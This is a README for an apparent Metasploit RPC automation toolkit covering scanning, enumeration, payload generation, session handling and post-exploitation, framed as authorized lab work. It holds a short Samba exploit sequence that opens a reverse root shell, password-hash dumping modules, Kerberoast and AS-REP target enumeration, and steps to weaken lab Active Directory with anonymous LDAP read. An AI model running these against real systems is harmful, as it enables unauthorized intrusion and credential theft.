# Metasploit RPC API — Automation

A hands-on toolkit that drives the Metasploit Framework programmatically
(through its RPC API and CLI tools) to automate a full workflow: discovering
live hosts on a network, finding open ports, enumerating services, generating a
payload and catching the session, then running post-exploitation. Each tool does
one job and hands off to the next. Results are stored in a local database and
browsed in the terminal or a small web viewer.

## Overview

```
 DISCOVER ─▶ SCAN ─▶ ENUMERATE ─▶ EXPLOIT ─▶ POST-EXPLOIT ─▶ VIEW
    │         │          │           │            │            │
  live      ports      read-only   payload +   gather info   terminal /
  hosts     into       auxiliaries handler     + privesc     web viewer
  (CIDR)    msf        into SQLite             into SQLite
```

| Stage | What it does | Tools |
|---|---|---|
| **Discover** | TCP sweep a CIDR → list of live hosts → `live_hosts.txt` | `host_discovery.go` |
| **Scan** | Fast port scan → nmap service detection → Metasploit workspace | `portscan.go`, `scan_import.py` |
| **Enumerate** | Run read-only auxiliary modules per service, store clean output | `enumerate.py`, `enum_modules.yaml`, `db.py` |
| **Exploit** | Interactive payload builder + matching handler | `payload_gen.py`, `handler.py` |
| **Post-exploit** | List sessions, run post modules per OS (info, hashes, privesc) | `post_exploit.py`, `post_modules.yaml` |
| **View** | Browse everything — hosts, ports, enum, post-exploitation | `view.py`, `app.py` |
| **Helpers** | Tag MSF hosts with their AD names (LDAP → DNS → MSF) | `resolve_names.py` |

**Data flow:**

```
host_discovery.go                 ─▶  live_hosts.txt (live IPs)
portscan.go + scan_import.py      ─▶  msf workspace (ports + services)
enum_modules.yaml + enumerate.py  ─▶  enum_results.db (findings + services)
payload_gen.py ─▶ .last_payload.json ─▶ handler.py (catches a session)
post_modules.yaml + post_exploit.py ─▶ enum_results.db (post_findings)
view.py / app.py                  ─▶  read the database
```

> ⚠️ Only scan, test, or deliver payloads to systems you own or have **written
> authorization** to test. Everything here assumes a lab / authorized setup.

---

## Prerequisites

| Tool | Check | Install (Kali / Debian) |
|---|---|---|
| Metasploit Framework | `msfconsole --version` | preinstalled on Kali |
| PostgreSQL | `sudo msfdb status` | preinstalled on Kali |
| Nmap | `nmap --version` | `sudo apt install nmap` |
| Go | `go version` | `sudo apt install golang-go` |
| Python 3 | `python3 --version` | preinstalled |
| ldapsearch / dig | `which ldapsearch dig` | `sudo apt install ldap-utils dnsutils` (for `resolve_names.py`) |

---

## Setup

### 1. Database

```bash
sudo msfdb init                              # first time only
sudo msfdb status
sudo systemctl start postgresql@18-main      # Kali's real instance is versioned
sudo systemctl enable postgresql@18-main
```

> `postgresql.service` on Kali is a wrapper (runs `/bin/true`), so
> `systemctl status postgresql` can say `active (exited)` while the DB is down.
> Always use `postgresql@18-main`. Find the exact name:
> `sudo systemctl list-units | grep -i postgres`

If an OS update causes a collation mismatch:
```bash
sudo -u postgres psql -d msf -c "ALTER DATABASE msf REFRESH COLLATION VERSION;"
```

### 2. Connection verification

```bash
msfconsole -q
```
```
msf > db_status
[*] Connected to msf. Connection type: postgresql.
```
If it shows `postgresql selected, no connection`:
```
msf > db_connect -y /usr/share/metasploit-framework/config/database.yml
```

### 3. Start the RPC server

```
msf > load msgrpc ServerHost=127.0.0.1 ServerPort=55552 User=msf Pass=<YOUR_PASSWORD> SSL=true
```
Verify it's listening (another terminal): `ss -tlnp | grep 55552`

The RPC server does **not** autostart — run `load msgrpc` in every new console,
or use the resource script below.

#### (Optional) Resource script for automatic load

```bash
cat > ~/.msf_rpc.rc <<'EOF'
db_connect -y /usr/share/metasploit-framework/config/database.yml
load msgrpc ServerHost=127.0.0.1 ServerPort=55552 User=msf Pass=<YOUR_PASSWORD> SSL=true
EOF
msfconsole -q -r ~/.msf_rpc.rc
```
Connecting the DB **before** loading msgrpc avoids the "Database Not Loaded"
error from the RPC server.

### 4. Python environment

```bash
python3 -m venv .venv
source .venv/bin/activate
pip install -r requirements.txt
```

> Tip: if a script reports `ModuleNotFoundError` while the prompt *looks* like a
> venv, the venv isn't actually active (a shell prompt detector is not
> activation). Run `.venv/bin/python3 <script>` directly, or
> `source .venv/bin/activate && hash -r`.

`.env` with your RPC credentials (kept out of git):
```bash
cat > .env <<'EOF'
MSF_RPC_HOST=127.0.0.1
MSF_RPC_PORT=55552
MSF_RPC_USER=msf
MSF_RPC_PASS=<YOUR_PASSWORD>
MSF_RPC_SSL=true
EOF
```

### 5. Build the Go tools

```bash
go build -o portscan portscan.go
go build -o host_discovery host_discovery.go
```

### 6. Smoke test

```bash
python3 smoke_test.py
```
If it prints the Metasploit version, the whole chain works: DB up, RPC
listening, credentials correct, library talking to the API.

### requirements.txt

```
pymetasploit3     # the RPC client library
python-dotenv     # loads .env credentials
pyyaml            # reads enum_modules.yaml / post_modules.yaml
flask             # web viewer (app.py)
tqdm              # progress bars
```

---

## Running it (each session)

Steps 1-5 above are one-time. Each new session you only need:

```bash
# 1. database up
sudo systemctl start postgresql@18-main

# 2. msfconsole with the DB + RPC loaded
msfconsole -q -r ~/.msf_rpc.rc

# 3. (another terminal) activate the venv, then run the scripts
source .venv/bin/activate
python3 smoke_test.py            # confirm the chain, then discover / scan / ...
```

---

## Quick Start Checklist

| # | Check | Command | Expected |
|---|-------|---------|----------|
| 1 | PostgreSQL up | `ss -tlnp \| grep 5432` | LISTEN on 5432 |
| 2 | DB connected | `db_status` (in console) | Connected (postgresql) |
| 3 | RPC listening | `ss -tlnp \| grep 55552` | LISTEN on 55552 |
| 4 | Python deps | `pip show pymetasploit3` | installed |
| 5 | Tools built | `ls portscan host_discovery` | binaries exist |
| 6 | API reachable | `python3 smoke_test.py` | prints version |

---

## Metasploit Commands

**Database & Workspaces**
```
db_status                // whether the DB is connected
db_connect -y <path>     // connect to the DB from a YAML file
workspace                // list workspaces (current marked with *)
workspace <name>         // switch workspace
workspace -a <name>      // add a workspace
workspace -d <name>      // delete a workspace
hosts                    // list hosts in the workspace
services                 // list services (open ports)
creds                    // list collected credentials
loot                     // list collected loot (files, hashes)
```

**Modules**
```
search <term>            // search for modules
use <module>             // load a module
show options             // show the module's options
set <OPT> <value>        // set an option (this session)
setg <OPT> <value>       // set a GLOBAL option (all modules)
run  (or exploit)        // execute the loaded module
back                     // unload the current module
```

**Sessions**
```
sessions                 // list active sessions
sessions -i <id>         // interact with a session
sessions -u <id>         // upgrade a shell to meterpreter
sessions -k <id>         // kill a session
background               // send the current session to the background
```

**Plugins & RPC**
```
load msgrpc ServerHost=127.0.0.1 ServerPort=55552 User=msf Pass=<PW> SSL=true
unload <plugin>
```

---

## Discover (network range → live hosts)

For a whole network, find which hosts are up **before** scanning each one.

```bash
./host_discovery 10.0.0.0/20                    # TCP sweep, writes live_hosts.txt
./host_discovery 10.0.0.0/16 -workers 1500      # tune concurrency (flags anywhere)
./host_discovery 10.0.0.0/24 -ports 445,3389 -timeout 500
./host_discovery 10.0.0.0/24 -o hosts.txt       # custom output file
./host_discovery 10.0.0.0/24 -o ""              # stdout only, no file
```

- **TCP discovery, not ICMP/ARP** — a host is "alive" if any probed port is OPEN
  (SYN-ACK) *or* CLOSED (RST). This crosses routers/VPNs and survives firewalls
  that drop ICMP (where `ping` fails).
- Default probe ports: `21,22,80,135,139,443,445,3306,3389,8080,8443`.
- **Writes `live_hosts.txt` automatically** (overwritten each run) so the scan
  step is one `-iL` away. `-o ""` disables the file.
- **Flags work in any position** (before or after the CIDR).
- **Auto-raises its own fd limit** (soft → hard) at startup, so high `-workers`
  don't hit "too many open files" — see **Performance & limits** below.
- Prints a per-probe diagnostic tally (`alive / refused / timeout / emfile /
  eaddr`) and loud warnings on fd/ephemeral-port exhaustion.

Flags: `-ports`, `-timeout <ms>`, `-workers`, `-o <file>`.

---

## Scan

Single target:
```bash
python3 -u scan_import.py <target>                 # curated common/AD ports
python3 -u scan_import.py <target> --full          # all ports 1-65535
python3 -u scan_import.py <target> --name kioptrix # custom workspace name
```

Whole network (feed the discovery output):
```bash
./host_discovery 10.0.0.0/20                              # -> live_hosts.txt
python3 -u scan_import.py -iL live_hosts.txt --name lab   # all hosts, one workspace
python3 -u scan_import.py -iL live_hosts.txt --name lab --full
```

What it does end to end:

1. If the target is a domain, resolve it to an IP (workspace keeps the readable name).
2. **portscan.go** finds the OPEN ports fast (concurrent TCP connect).
3. **nmap -sV** deep-scans only those open ports → XML.
4. Create/reuse a workspace and switch into it.
5. Import the nmap XML into that workspace.
6. Set `RHOSTS` globally to the scanned hosts.

Two tools because nmap on all 65535 ports is slow — the Go scanner finds the open
ports in seconds so nmap only deep-scans a handful. The temp XML is auto-deleted.

**Incremental / per-host scanning.** `scan_import.py` is **additive**: it
*reuses* an existing workspace and MSF merges the import, so re-scanning a single
host updates just that host and leaves the others intact — ideal for labs with
many machines where you don't want to re-scan everything:
```bash
python3 -u scan_import.py 10.0.129.94 --name lab   # add / refresh one host only
```
`-iL` needs `--name` (several hosts must share a named workspace).

### portscan.go — ports, profiles, flags

`scan_import.py` calls `portscan.go`. You can also run it directly.

```bash
./portscan 10.0.130.208                       # curated common/AD port set
./portscan 10.0.130.208 1 65535               # full range (auto "fast" profile)
./portscan -workers 1500 -timeout 800 10.0.130.208 1 65535
```

- **No range → a curated set of ~45 common + AD/Windows + web/db/mgmt ports**
  (includes the *high* ports a plain `1-1024` sweep misses: RDP 3389, WinRM
  5985/5986, MSSQL 1433, web 8080/8443, AD Web Services 9389, RPC 47001/49152+).
- **A range → full scan** with an automatic **fast profile** for large ranges
  (more workers, no feed-rate cap, slightly longer timeout, 1 retry).
- **Tunables** (precedence: **flag > env var > auto-profile**):

  | Flag | Env var | Meaning |
  |---|---|---|
  | `-workers N` | `PORTSCAN_WORKERS` | concurrent workers |
  | `-timeout MS` | `PORTSCAN_TIMEOUT_MS` | dial timeout (ms) |
  | `-retries N` | `PORTSCAN_RETRIES` | retries per timed-out port |
  | `-rate N` | `PORTSCAN_RATE` | probes/sec (0 = unlimited) |

  Flags work **before or after** the target.
- **fd limit:** portscan only **reads** the limit and **warns** if `workers`
  exceeds it (it does *not* change `ulimit` — the orchestrator does, see below).
  The progress line shows the active `fd=` value.
- **Diagnostics:** every run prints a per-probe tally and names the two
  self-inflicted failure modes so a bad result is never silent:
  ```
  [i] probes: open=19 refused/closed=... timeout/filtered=... emfile=0 eaddr=0 other=0
  [!] fd EXHAUSTION: N x 'too many open files' ...     (raise ulimit / lower -workers)
  [!] EPHEMERAL PORT EXHAUSTION: N x 'cannot assign...' (lower -workers/-rate)
  ```

---

## Performance & limits (workers, ulimit, the VPN ceiling)

Scanning speed and reliability come down to a few limits. There are **two
different families**, and they fail in different ways:

| | **OS / local limits** | **Network limit** |
|---|---|---|
| What | `fd`, `ulimit -n`, `EMFILE` | link packet-forwarding ceiling (e.g. a VPN) |
| Nature | deterministic, readable | empirical, must be measured |
| You control it? | **yes** (raise `ulimit`) | **no** (it's the pipe's capacity) |
| Shows up as | error: `too many open files` | silent loss: `refused=0`, `rxpck/s≈0`, lost ports |
| Fix | raise `ulimit -n` ≥ workers | **lower** `-workers` |

**Terms.** A **file descriptor (fd)** is the OS handle for each open socket — one
per concurrent connection. **`ulimit -n`** is the per-process cap on fds (soft =
active, hard = ceiling you can raise soft up to, no root needed). **`EMFILE`**
("too many open files") is the error when a process exceeds its fd cap — the scan
then reports open ports as *closed* (false negatives). A **VPN pps ceiling** is a
separate, network thing: a WireGuard tunnel forwards only so many packets/sec
(measured ~17k pps in one lab); beyond it, extra workers just queue and drop.

**fd handling in this toolkit.** Top-level tools raise their own soft limit to
the hard limit at startup; the child inherits it:

| Tool | Role | fd limit |
|---|---|---|
| `scan_import.py` | top-level orchestrator | **raises** soft → hard |
| `host_discovery` | top-level (standalone) | **raises** soft → hard |
| `portscan` | child of `scan_import` | **read-only check** + warn (inherits) |

Run `portscan` by hand with high `-workers`? Raise the limit yourself first:
```bash
ulimit -n 65535        # per-shell; portscan's own run reports the active fd=
```

**Choosing `-workers`.** More workers is *not* always faster. Over a VPN the
**return path** saturates long before the send side does — past the sweet spot,
*more workers find FEWER ports* (responses, even RSTs, get dropped). Rules of
thumb over a lossy VPN:

- Host discovery of a /16–/20: `-workers 1000–1500`.
- Full port scan of one host: the auto profile (~600) is reliable; `-workers`
  up to ~1500–2000 is fine. Avoid 3000+ over a VPN — results become random.
- The telltale sign of over-cranking: `refused=0` with everything `timeout` —
  the path is dropping replies. Back off the workers.

---

## Enumerate

```bash
python3 enumerate.py <workspace> --dry-run        # show what WOULD run, run nothing
python3 enumerate.py <workspace>                  # run and store results
python3 enumerate.py <workspace> --jobs 10        # more parallelism (default 6)
python3 enumerate.py <workspace> --host 10.0.0.5  # enumerate ONE host only
```

Runs **read-only** enumeration auxiliaries against each service and stores the
clean output in `enum_results.db`. No brute-force / `*_login` modules — those
need credentials and are attacks, not enumeration.

- **Parallel execution** — modules run concurrently (`--jobs N`, default 6), each
  in its own console. A 30-module workspace drops from minutes to tens of
  seconds. Lower `--jobs` to 1 if the RPC server struggles with many consoles.
- **Per-host runs** — `--host <ip>` plans and replaces only that host's
  findings/services; the other hosts in the workspace are untouched. Pairs with
  incremental scanning (`scan_import.py <ip> --name <ws>`).
- **Safe module loading** — each module is `use`d and verified before options are
  set, so a bad/missing module name can't leak `set` commands into the global
  datastore (that once made SMB modules hit the wrong port). SMB modules
  additionally `unset RPORT` (they handle 139/445 themselves).

### Service → module mapping

Matching is **port/banner aware first, then by service name**, because nmap
mislabels some services. See `normalize_service()`:

| Port / banner | Mapped to | Why |
|---|---|---|
| 5985 / 5986, banner `Microsoft-HTTPAPI` | **winrm** | WinRM, not a web server |
| 593, name `ncacn_http` | **skipped** | RPC-over-HTTP, not web, no simple aux |
| 3268 / 3269 | **skipped** | Global Catalog = redundant with each DC's 389 |
| name contains `http` / `https` | http / https | real web servers |
| `netbios-ssn`, `microsoft-ds` | smb | aliases |
| direct name match (ssh, ftp, mysql…) | that key | from the YAML |

> The GC (3268) is skipped because, with the auto base DN, it just duplicates the
> domain's own 389 query. Add a `gc:` key (with `BASEDN: ''`) to `enum_modules.yaml`
> if you want true forest-wide GC enumeration from a single DC.

### enum_modules.yaml (data, not code)

Each service maps to a list of modules. An entry is either a **bare string** or a
**dict with options** (ACTION, BIND_DN/BIND_PW, BASEDN, QUERY_FILTER…):

```yaml
smb:
  no_rport: true                 # SMB manages its own port, rejects RPORT
  modules:
    - scanner/smb/smb_version
    - scanner/smb/smb_enumshares
    - scanner/smb/smb_lookupsid

winrm:
  modules:
    - scanner/winrm/winrm_auth_methods

ldap:
  modules:
    - module: gather/ldap_query
      options: { ACTION: ENUM_DOMAIN }
    - module: gather/ldap_query
      options: { ACTION: ENUM_ACCOUNTS }               # all domain users
    - module: gather/ldap_query
      options: { ACTION: ENUM_USER_ASREP_ROASTABLE }   # AS-REP targets
    - module: gather/ldap_query
      options: { ACTION: ENUM_USER_SPNS_KERBEROAST }   # kerberoast targets
    # with creds once you have them:
    # - module: gather/ldap_query
    #   options: { ACTION: ENUM_LAPS_PASSWORDS, BIND_DN: 'lab\user', BIND_PW: 'Pass' }
```

Adding a service/module is usually just a YAML edit — no code change. Re-running a
workspace replaces its rows (clean current picture, no duplicates); `--host`
replaces only that host's rows.

The database (`enum_results.db`) is created automatically the first time a script
touches it. To create it up front:
```bash
python3 db.py        # creates enum_results.db + tables, lists workspaces
```

---

## Helper — resolve AD host names

Once anonymous (or authenticated) LDAP read is available, tag the bare IPs in a
workspace with their real AD computer names, so `hosts` shows `DC01 / WS01 / WS02`:

```bash
python3 resolve_names.py <workspace> <dc_ip> [<dc_ip> ...]
python3 resolve_names.py lab 10.0.130.208 10.0.141.32     # both forest domains
```

It reads each DC's base DN from RootDSE, lists computers over LDAP, forward-
resolves each `dNSHostName` against the DC's DNS (`dig`), and sets the name in MSF
(`db.report_host`). Requires `ldapsearch` + `dig` on PATH.

---

## Exploit — Payload & Handler

```bash
python3 payload_gen.py        # interactive msfvenom wizard
python3 handler.py            # matching multi/handler for the last payload
python3 handler.py --show     # print settings/resource script, don't launch
```

```
payload_gen.py  ─▶  .last_payload.json  ─▶  handler.py
```

`payload_gen.py` walks platform → payload → LHOST (your LAN IP is suggested) →
LPORT → format → optional encoder → output file. Payloads are saved under
`payloads/` and the settings written to `.last_payload.json`. `handler.py` reads
that, builds the `multi/handler` and launches an interactive msfconsole; the
session opens there when the payload connects.

Match the payload **arch** to the target — Metasploitable 2 is 32-bit, so use x86.

On old targets, exploit modules are more reliable than custom payloads. Samba
gives a clean root shell (set the port or it targets the wrong one):
```
use exploit/multi/samba/usermap_script
set RHOSTS <target>
set RPORT 139
set payload cmd/unix/reverse
run
```

---

## Post-Exploitation

The post-access twin of the enumeration stage: same config-driven pattern, keyed
on the session's **OS** instead of a service, run against an open session.

```bash
python3 post_exploit.py                   # list open sessions, then exit
python3 post_exploit.py -s <id>           # run OS-matched post modules
python3 post_exploit.py -s <id> --dry-run # show what WOULD run
python3 post_exploit.py -s <id> -w <name> # tag results with a workspace
```

It lists sessions, detects the session OS, runs that OS's modules **plus** the
`multi` ones, cleans the output, and stores each result in `post_findings`.
Re-running replaces that session's rows.

Most post modules need a **meterpreter** session — upgrade a shell first with
`sessions -u <id>`. The RPC API only sees sessions in the same msf instance that
`msgrpc` is loaded in.

The OS → modules map is `post_modules.yaml`:

```yaml
linux:
  - post/linux/gather/enum_system
  - post/linux/gather/hashdump
multi:
  - post/multi/gather/env
  - post/multi/recon/local_exploit_suggester   # privesc audit
```

`multi` modules run regardless of OS.

---

## Viewing results

Two read-only viewers read `enum_results.db` (neither touches msf):

```bash
python3 view.py <workspace>   # terminal: colored ports table + module output
python3 app.py                # web viewer at http://127.0.0.1:5000
```

The web viewer (dark terminal theme):

- **Grouped per host** — each host from discovery gets its own block with an
  inferred **role** (Domain Controller / Windows host / SMB host / Web host),
  derived from its open ports (e.g. `88 + 389` → Domain Controller), plus its
  ports table and enumeration cards.
- **Sticky host jump-nav** — clickable chips at the top scroll straight to a host.
- **Status badges** — findings are `found` (has `[+]`), `empty` (ran, returned no
  data — e.g. an LDAP query with no matches), or `failed` (a real error: login
  failed, refused, module error). "empty" is yellow, not red.
- **Live search filter** across host/service/module/output.
- **Delete** — a 🗑 button per workspace on the index removes it (all tables)
  dynamically. The viewer binds to `127.0.0.1` only.

### Querying the DB directly (sqlite3)

`enum_results.db` has three tables: `findings`, `services`, `post_findings`.

```bash
sqlite3 enum_results.db
```
```sql
.headers on
.mode column
SELECT DISTINCT workspace FROM services;
SELECT target, port, name, info FROM services WHERE workspace='lab' ORDER BY target, port;
SELECT target, port, service, module FROM findings WHERE workspace='lab';
SELECT raw_output FROM findings WHERE module LIKE 'ldap_query%';
```

One-liners:
```bash
sqlite3 enum_results.db "SELECT module, target, port FROM findings WHERE workspace='lab';"
python3 db.py                           # list workspaces + counts
# delete a workspace from the CLI:
sqlite3 enum_results.db "DELETE FROM findings WHERE workspace='old'; \
  DELETE FROM services WHERE workspace='old'; DELETE FROM post_findings WHERE workspace='old';"
```

---

## Appendix — AD lab: enabling anonymous LDAP (lab only)

To practice LDAP enumeration without credentials, open anonymous read on a lab DC
(**never in production** — it weakens the directory). Two parts:

```powershell
# 1. Allow anonymous LDAP operations (forest-wide; dsHeuristics 7th char = 2)
$cfg = (Get-ADRootDSE).configurationNamingContext
Set-ADObject -Identity "CN=Directory Service,CN=Windows NT,CN=Services,$cfg" `
             -Replace @{dSHeuristics='0000002'}

# 2. Grant ANONYMOUS LOGON read on the domain (applies live, no restart) — run
#    per domain in a multi-domain forest:
dsacls "DC=lab,DC=local"       /G "ANONYMOUS LOGON:GR" /I:T
dsacls "DC=corp,DC=lab,DC=local" /G "ANONYMOUS LOGON:GR" /I:T
```

`dsacls` (a direct ACE on the anonymous SID) is more reliable than adding
Anonymous Logon to *Pre-Windows 2000 Compatible Access*, which only takes effect
after an `NTDS` restart. `AdminSDHolder`-protected accounts (Administrator,
krbtgt, admins) won't be readable anonymously — that's expected. Verify:

```bash
ldapsearch -x -H ldap://10.0.130.208 -b "DC=lab,DC=local" "(objectClass=user)" sAMAccountName
```

---

## Troubleshooting

**PostgreSQL "connection refused"** — the versioned instance isn't running:
```bash
sudo systemctl start postgresql@18-main
ss -tlnp | grep 5432
```

**RPC "Database Not Loaded"** — the RPC console isn't DB-connected:
```
msf > db_connect -y /usr/share/metasploit-framework/config/database.yml
msf > unload msgrpc
msf > load msgrpc ServerHost=127.0.0.1 ServerPort=55552 User=msf Pass=<PW> SSL=true
```
Usually Postgres wasn't really running — start it first.

**RPC listening but Python hangs on login** — stale RPC instance:
```bash
ss -tlnp | grep 55552     # find the pid
kill -9 <pid>
msfconsole -q -r ~/.msf_rpc.rc
```

**Python: authentication failed** — `.env` password must match the `load msgrpc`
password.

**Scan reports `No open ports` / misses ports** — check the diagnostic line:
- `emfile > 0` → fd exhaustion: raise `ulimit -n` or lower `-workers`.
- `refused=0` and everything `timeout` → network (VPN) saturation: **lower**
  `-workers` (see Performance & limits).

**enumerate: a service runs nothing / runs the wrong modules** — check
`enum_modules.yaml` entries are proper YAML **lists** (each line starts with
`- `); a bare string gets iterated character-by-character. Use `--dry-run` to see
the planned modules before running.

---

## Files

```
Discover
  host_discovery.go  Concurrent TCP host sweep of a CIDR -> live_hosts.txt

Scan
  portscan.go        Fast concurrent Go port scanner (curated/full, tunable)
  scan_import.py     Pipeline: portscan -> nmap -> Metasploit workspace (single or -iL)
  smoke_test.py      RPC connection check

Enumerate
  enum_modules.yaml  Service -> auxiliary modules map (strings or module+options)
  enumerate.py       Runs the mapped auxiliaries in parallel, stores clean output
  db.py              SQLite storage layer (all SQL lives here)

Exploit
  payload_gen.py     Interactive msfvenom payload generator
  handler.py         Starts a matching multi/handler for the last payload

Post-exploit
  post_modules.yaml  OS -> post modules map (edit to extend)
  post_exploit.py    Lists sessions, runs the mapped post modules, stores output

View / helpers
  view.py            Terminal viewer
  app.py             Flask web viewer (per-host grouping, roles, delete)
  resolve_names.py   LDAP computer names -> DNS -> MSF host names

requirements.txt     Python dependencies
.env                 RPC credentials (NOT committed)
.gitignore           Keeps secrets/binaries/data out of git
```

Flat directory on purpose — scripts import each other and read their configs /
JSON next to them. Keep `.env`, `enum_results.db`, `portscan`, `host_discovery`,
`live_hosts.txt`, `payloads/`, `*.rc`, `*.xml` and `.last_payload.json` out of git
(`.gitignore`).
